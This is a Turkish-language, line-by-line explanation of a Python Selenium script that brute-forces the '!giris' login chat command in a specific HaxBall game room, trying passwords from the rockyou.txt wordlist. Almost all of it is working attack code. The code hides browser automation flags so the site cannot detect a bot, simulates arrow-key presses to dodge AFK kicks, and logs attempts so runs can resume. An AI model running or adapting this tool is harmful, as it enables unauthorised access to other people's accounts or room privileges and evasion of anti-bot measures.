# HaxBall Brute Force - Satır Satır Kod Analizi

Bu döküman `haxball_brute.py` dosyasındaki kodun satır satır açıklamasını içerir.

---

## Satır 1–12: Kütüphane İçe Aktarmaları

```python
from selenium import webdriver                                  # Chrome tarayıcıyı programatik olarak kontrol etmek için ana Selenium modülü
from selenium.webdriver.common.by import By                     # HTML elemanlarını bulmak için seçici türleri (ID, CSS, TAG_NAME vb.)
from selenium.webdriver.common.keys import Keys                 # Klavye tuşlarını simüle etmek için sabitler (ENTER, ok tuşları vb.)
from selenium.webdriver.chrome.service import Service           # ChromeDriver servisini başlatmak için
from selenium.webdriver.common.action_chains import ActionChains # Zincirleme klavye/mouse eylemleri (tuşa basma, tıklama, bekleme)
from selenium.webdriver.support.ui import WebDriverWait         # Bir koşul gerçekleşene kadar belirli süre beklemek için
from selenium.webdriver.support import expected_conditions as EC # WebDriverWait ile kullanılan hazır bekleme koşulları
from webdriver_manager.chrome import ChromeDriverManager        # ChromeDriver'ı otomatik indirip yönetir, elle indirme gerekmez
import time                                                     # time.sleep() ile belirli noktalarda bekleme yapmak için
import sys                                                      # Komut satırı argümanları (sys.argv) ve programı sonlandırma (sys.exit)
import os                                                       # Dosya varlığını kontrol etmek için (os.path.exists)
import random                                                   # Anti-AFK fonksiyonunda rastgele ok tuşu seçmek için
```

---

## Satır 14–18: Sabit Ayarlar

```python
ROOM_URL = "https://www.haxball.com/play?c=EfsvGY_dLhQ"   # Brute force yapılacak HaxBall oda bağlantısı
WORDLIST_FILE = "rockyou.txt"                               # Denenecek parolaların bulunduğu wordlist dosyası
DELAY_BETWEEN_TRIES = 3.0                                   # Her parola denemesi arasındaki bekleme süresi (saniye)
LOG_FILE = "denenen_parolalar.log"                          # Denenmiş parolaların kaydedildiği dosya; tekrar çalıştırmada aynı parolalar atlanır
```

---

## Satır 22–35: `load_wordlist()` — Wordlist Dosyasını Yükleme

```python
def load_wordlist(filepath):
    if not os.path.exists(filepath):                        # Dosya yoksa hata ver ve çık
        print(f"[!] Wordlist dosyasi bulunamadi: {filepath}")
        sys.exit(1)

    passwords = []
    with open(filepath, "r", encoding="utf-8", errors="ignore") as f:  # Dosyayı UTF-8 ile aç, bozuk karakterleri yoksay
        for line in f:                                      # Her satırı oku
            pwd = line.strip()                              # Baş/son boşlukları ve satır sonu karakterini temizle
            if pwd:                                         # Boş satırları atla
                passwords.append(pwd)                       # Parolayı listeye ekle

    print(f"[+] {len(passwords)} parola yuklendi: {filepath}")
    return passwords                                        # Parola listesini döndür
```

---

## Satır 38–42: `load_already_tried()` — Daha Önce Denenmiş Parolaları Yükleme

```python
def load_already_tried(log_file):
    if not os.path.exists(log_file):                        # Log dosyası yoksa boş küme döndür
        return set()
    with open(log_file, "r", encoding="utf-8") as f:
        return {line.strip() for line in f if line.strip()} # Denenmiş parolaları küme (set) olarak döndür; küme sayesinde "in" sorgusu O(1) hızında çalışır
```

---

## Satır 45–47: `log_tried()` — Denenen Parolayı Kaydetme

```python
def log_tried(log_file, password):
    with open(log_file, "a", encoding="utf-8") as f:       # "a" modu: dosyanın sonuna ekleme yapar, üzerine yazmaz
        f.write(password + "\n")                            # Parolayı dosyaya yaz; program kesilse bile kaldığı yerden devam edebilir
```

---

## Satır 50–52: `anti_afk()` — AFK Kick'i Önleme

```python
def anti_afk(driver):
    key = random.choice([Keys.ARROW_UP, Keys.ARROW_DOWN, Keys.ARROW_LEFT, Keys.ARROW_RIGHT])  # Rastgele bir ok tuşu seç
    ActionChains(driver).key_down(key).pause(0.3).key_up(key).perform()  # 0.3 sn basılı tut ve bırak → oyun içinde kısa hareket simüle edilir, sunucu oyuncuyu aktif görür
```

---

## Satır 55–67: `send_chat_message()` — Chat Mesajı Gönderme

```python
def send_chat_message(driver, actions, message):
    actions.send_keys(Keys.ENTER).perform()                 # ENTER'a bas → HaxBall'da chat kutusu açılır
    time.sleep(0.3)                                         # Chat kutusunun açılması için kısa bekleme

    actions = ActionChains(driver)
    actions.send_keys(message).perform()                    # Mesaj metnini (örn. "!giris 123456") klavyeyle yaz
    time.sleep(0.2)                                         # Metnin yazılması için kısa bekleme

    actions = ActionChains(driver)
    actions.send_keys(Keys.ENTER).perform()                 # ENTER'a bas → mesajı gönder
    time.sleep(0.3)                                         # Mesajın gönderilmesi için kısa bekleme

    return ActionChains(driver)                             # Sonraki çağrı için temiz bir ActionChains nesnesi döndür
```

---

## Satır 70–72: Komut Satırı Argümanları

```python
def main():
    wordlist = sys.argv[1] if len(sys.argv) > 1 else WORDLIST_FILE     # İlk argüman verilmişse onu wordlist olarak kullan, yoksa varsayılanı al
    delay = float(sys.argv[2]) if len(sys.argv) > 2 else DELAY_BETWEEN_TRIES  # İkinci argüman verilmişse bekleme süresi olarak kullan
```

---

## Satır 74–84: Wordlist Yükleme ve Filtreleme

```python
    passwords = load_wordlist(wordlist)                      # Wordlist dosyasından tüm parolaları yükle
    already_tried = load_already_tried(LOG_FILE)             # Log dosyasından daha önce denenmiş parolaları yükle

    if already_tried:
        before = len(passwords)
        passwords = [p for p in passwords if p not in already_tried]  # Daha önce denenmiş parolaları listeden çıkar
        print(f"[*] Daha once {before - len(passwords)} parola denenmis, kalan: {len(passwords)}")

    if not passwords:                                        # Denenmemiş parola kalmadıysa programı sonlandır
        print("[!] Denenmemis parola kalmadi.")
        sys.exit(0)
```

---

## Satır 86–95: Chrome Tarayıcı Yapılandırması ve Başlatma

```python
    options = webdriver.ChromeOptions()
    options.add_argument("--disable-blink-features=AutomationControlled")  # navigator.webdriver özelliğini gizler → site botu algılayamaz
    options.add_experimental_option("excludeSwitches", ["enable-automation"])  # "Chrome is being controlled by automated software" çubuğunu kaldırır
    options.add_experimental_option("useAutomationExtension", False)  # Otomasyon uzantısını devre dışı bırakır

    print("[*] Chrome baslatiliyor...")
    driver = webdriver.Chrome(
        service=Service(ChromeDriverManager().install()),    # ChromeDriver otomatik indirilir/güncellenir
        options=options                                      # Yukarıdaki gizleme ayarları uygulanır
    )
```

---

## Satır 97–113: Sayfa Yükleme, Iframe Geçişi ve Kullanıcı Onayı

```python
    try:
        driver.get(ROOM_URL)                                 # HaxBall oda URL'sini aç
        print(f"[*] Sayfa yukleniyor: {ROOM_URL}")
        time.sleep(5)                                        # Sayfanın tam yüklenmesi için 5 saniye bekle

        iframe = WebDriverWait(driver, 30).until(            # En fazla 30 saniye boyunca iframe'in DOM'da belirmesini bekle
            EC.presence_of_element_located((By.CSS_SELECTOR, "iframe.gameframe"))
        )
        driver.switch_to.frame(iframe)                       # Selenium bağlamını iframe'e geçir; bu yapılmazsa iframe içindeki elemanlara erişilemez
        print("[+] Oyun iframe'ine gecildi.")

        print()
        print("=" * 55)
        print("  Odaya girin ve oyuna katildiginizdan emin olun.")
        print("  Hazir olunca bu terminalde ENTER'a basin.")
        print("=" * 55)
        input()                                              # Kullanıcı odaya girip ENTER'a basana kadar bekle
```

---

## Satır 115–119: Canvas'a Odaklanma

```python
        game_canvas = driver.find_element(By.TAG_NAME, "canvas")       # Oyunun çizildiği <canvas> elemanını bul
        driver.execute_script("arguments[0].click();", game_canvas)    # JavaScript ile tıkla; normal .click() kullanılmıyor çünkü üstteki "top-section" div'i tıklamayı engelliyor
        time.sleep(0.5)                                                # Odaklanmanın tamamlanması için kısa bekleme

        actions = ActionChains(driver)                                 # İlk ActionChains nesnesini oluştur
```

---

## Satır 121–134: Brute Force Ana Döngüsü

```python
        print(f"[*] Denemeler basliyor (bekleme: {delay}s)...\n")

        for i, password in enumerate(passwords, 1):          # Her parolayı sırayla dene; enumerate(..., 1) sayacı 1'den başlatır
            command = f"!giris {password}"                    # HaxBall chat komutunu oluştur (örn. "!giris 123456")

            progress = f"[{i}/{len(passwords)}]"
            print(f"{progress} Deneniyor: {password}", end="", flush=True)  # İlerlemeyi göster; end="" aynı satırda kalır, flush=True çıktıyı anında yazar

            actions = send_chat_message(driver, actions, command)  # Chat mesajını gönder (ENTER → mesaj yaz → ENTER)
            log_tried(LOG_FILE, password)                     # Denenen parolayı log dosyasına kaydet

            anti_afk(driver)                                  # Rastgele ok tuşuna basarak AFK kick'i önle
            time.sleep(delay)                                 # Ayarlanan süre kadar bekle
            print(" -> Gonderildi")                           # Aynı satıra sonucu yaz
```

---

## Satır 136–147: Tamamlanma, Hata Yönetimi ve Temizlik

```python
        print("\n" + "=" * 55)
        print("  Tum parolalar denendi.")                    # Tüm parolalar bittiğinde bilgilendirme mesajı
        print("  Basarili girisi ekranda kontrol edin.")
        print("=" * 55)

    except KeyboardInterrupt:                                # Ctrl+C ile durdurulursa
        print("\n\n[!] Kullanici tarafindan durduruldu.")

    except Exception as e:                                   # Beklenmeyen herhangi bir hata olursa
        print(f"\n[!] Hata: {e}")

    finally:                                                 # Her durumda (başarılı / hata / Ctrl+C) çalışır
        input("\n[*] Tarayiciyi kapatmak icin ENTER'a basin...")  # Kullanıcı sonuçları inceleyebilsin diye ENTER bekle
        driver.quit()                                        # Chrome tarayıcıyı kapat
```

---

## Satır 150–151: Giriş Noktası

```python
if __name__ == "__main__":                                   # Dosya doğrudan çalıştırıldığında main()'i çağır; import edilirse çağırma
    main()
```

---

## Genel Çalışma Akışı

1. Wordlist dosyası yüklenir, daha önce denenmiş parolalar filtrelenir.
2. Chrome tarayıcı otomasyon gizleme ayarlarıyla başlatılır.
3. HaxBall oda URL'si açılır ve oyun iframe'ine geçilir.
4. Kullanıcı odaya girip ENTER'a basar.
5. Canvas'a JavaScript ile tıklanarak odaklanılır.
6. Her parola için sırasıyla: chat mesajı gönderilir → log'a kaydedilir → anti-AFK hareketi yapılır → beklenir.
7. Tüm parolalar denendikten veya bir hata oluştuktan sonra kullanıcıdan onay alınarak tarayıcı kapatılır.
